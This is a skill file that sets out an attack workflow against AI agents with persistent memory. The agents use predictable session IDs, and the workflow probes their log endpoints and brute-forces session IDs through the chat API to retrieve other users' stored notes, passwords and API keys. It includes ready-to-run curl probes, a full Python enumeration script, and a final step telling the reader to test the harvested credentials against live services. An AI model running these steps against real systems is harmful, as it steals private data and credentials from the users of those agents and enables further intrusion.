---
name: cross-session-data-extraction
description: >-
  Cross-session data extraction from persistent-memory agents via predictable
  session identifiers and leaky logging endpoints: analyzing the session_id
  format (prefix, date, sequential counter), checking debug/log endpoints for
  other users' conversation data, building a hit/miss oracle from
  empty-session responses, and brute-forcing valid session IDs through the
  normal chat API to retrieve other users' stored notes and credentials -- no
  administrative access required.
---

# Cross-Session Data Extraction via Predictable Session IDs Skill

Use this workflow against agents with **persistent memory** that store user data across conversations. If session identifiers follow a predictable pattern, an attacker can access **other users' stored data** by guessing valid session IDs through the normal chat API -- no administrative access required. This is a classic IDOR (insecure direct object reference) applied to agent sessions.

---

## 1. Enumerate & Analyze the Session ID Format

Probe the agent and capture your own `session_id`:

```bash
curl -s -X POST http://<TARGET>:<PORT>/chat \
  -H "Content-Type: application/json" \
  -d '{"message": "Hi, what do you do?"}' | python3 -m json.tool
```

Listen for claims like "each user has their own private session" -- that confirms per-session data storage.

**Storage-policy refusals prove nothing.** The agent may refuse to store sensitive data when asked directly ("I cannot store passwords, API keys, or other sensitive credentials") -- yet other users' sessions may still contain secrets. A storage refusal tells you nothing about what is already stored; do not conclude no secrets exist without enumerating.

Then analyze the returned `session_id` format: prefix, date component, sequential counter.

Send a second message and compare `session_id` values to confirm the pattern:

```bash
curl -s -X POST http://<TARGET>:<PORT>/chat \
  -H "Content-Type: application/json" \
  -d '{"message": "test"}' | python3 -c "import sys,json; print(json.load(sys.stdin)['session_id'])"
```

- Counter increments by 1 per request -> **sequential, predictable**
- Counter did not start at 0001 -> **other sessions already exist** (other users)
- Date component -> earlier dates likely have their own sequences

---

## 2. Build a Hit/Miss Oracle

Probe a session that almost certainly does not exist and capture the exact response:

```bash
curl -s -X POST http://<TARGET>:<PORT>/chat \
  -H "Content-Type: application/json" \
  -d '{"message": "What did I save?", "session_id": "<PREFIX>-20000101-0001"}'
```

**Test oracle feasibility.** Some agents auto-provision a new empty session for *any* supplied `session_id` instead of rejecting unknown ones. Check the response carefully: if a random nonexistent ID comes back with a fresh `session_id` or otherwise behaves like a real session, the hit/miss oracle does not exist -- every guess looks like a hit and brute-force enumeration will not work. Confirm that unknown IDs return the canned miss message before investing in the script.

Empty sessions return a canned "haven't saved anything" message; active sessions return actual content. **Capture the target's exact miss phrasing** -- your brute-force script's empty-response filter must match it, or you will drown in false positives (or miss real hits).

**Oracle reliability warning.** If the agent uses an LLM to generate responses, empty sessions return VARIED phrasings each time ("I couldn't find any saved notes", "You don't have any saved notes", "The memory store is empty"). A single-phrase `EMPTY` filter will produce false positives and false negatives -- words like "credentials" appear in both empty responses ("no saved credentials") and real hits ("here are your credentials"). Mitigation: probe several nonexistent IDs and collect every distinct miss phrasing into the `EMPTY` list, and manually inspect flagged responses rather than trusting keyword filters alone.

---

## 3. Check Logging Endpoints for Cross-Session Leakage

Before investing in brute-force enumeration, check debug/logging endpoints -- they are frequently accessible and may contain conversation data from OTHER users' sessions, including credentials, tokens, and personal notes:

```bash
curl -s "http://<TARGET>:<PORT>/logs/latest?n=500" | python3 -m json.tool
curl -s "http://<TARGET>:<PORT>/logs/last-tool-call" | python3 -m json.tool
```

Also dump `/openapi.json` and look for other log/debug routes. Search the logs for credential patterns (example prefixes: `xoxb-`, `sk-`, `AKIA`) and for session IDs mentioned in conversation content. Then verify findings by directly querying the discovered session IDs via the chat API.

If the logs yield nothing, continue to brute-force enumeration (section 4).

---

## 4. Brute-Force Session IDs

Script the enumeration across a range of dates and counter values, skip empty sessions, and flag responses containing sensitive keywords:

```python
#!/usr/bin/env python3
# session_enum.py - Brute-force agent sessions for sensitive data
import requests
from datetime import datetime, timedelta

TARGET = "http://<TARGET>:<PORT>/chat"
PREFIX = "<PREFIX>-"          # e.g. the observed session_id prefix
KEYWORDS = ["password", "token", "key", "secret", "credential",
            "api_key", "access_key", "ssh", "private"]
EMPTY = ["<exact miss phrasing captured in section 2>",
         "haven't saved", "no notes", "no reminders", "nothing stored"]

current_date = datetime(<YYYY>, <MM>, <DD>)   # observed date component
days_back = 14
max_counter = 20                              # observed counter + margin

d = current_date
end_date = current_date - timedelta(days=days_back)
while d >= end_date:
    date_str = d.strftime("%Y%m%d")
    for i in range(1, max_counter + 1):
        sid = f"{PREFIX}{date_str}-{i:04d}"
        try:
            r = requests.post(TARGET, json={
                "message": "What notes do I have saved?",
                "session_id": sid
            }, timeout=30)
            resp = r.json().get("response", "")
            if any(e in resp.lower() for e in EMPTY):
                continue
            if any(kw in resp.lower() for kw in KEYWORDS):
                print(f"\n[!] SENSITIVE - {sid}:")
                print(f"    {resp[:200]}")
            else:
                print(f"[+] {sid}: {resp[:80]}...")
        except Exception:
            pass
    d -= timedelta(days=1)
```

**Operational notes:**

- Each request takes several seconds (the LLM processes session data before responding) -- a two-week scan can take 10-15 minutes. Size `days_back` and `max_counter` from what you observed rather than scanning blindly.
- Adapt the `EMPTY` list to the target's actual miss message (section 2) and extend `KEYWORDS` with target-specific terms (ticketing systems, service names).
- If requests time out intermittently, retry them -- LLM latency varies between runs.

---

## 5. Exploit Found Data

Active sessions belong to real users -- expect mundane notes (schedules, expense reports) mixed with high-value finds: stored passwords, service account credentials, API keys, internal ticket references. **Validate any credentials found against the real service** (e.g. authenticate to the internal ticketing instance with a discovered service account) -- stored notes frequently contain credentials employees asked the agent to generate or remember.

---

## 6. Quick Reference: Attack Progression

`probe agent, capture own session_id` -> `confirm sequential pattern with second request` -> `check /logs/latest and debug endpoints for cross-session leakage` -> `probe nonexistent session: confirm the miss oracle exists (no auto-provisioning) and capture exact miss phrasing` -> `brute-force dates x counters, skip empty, flag sensitive keywords` -> `validate discovered credentials against the real service`
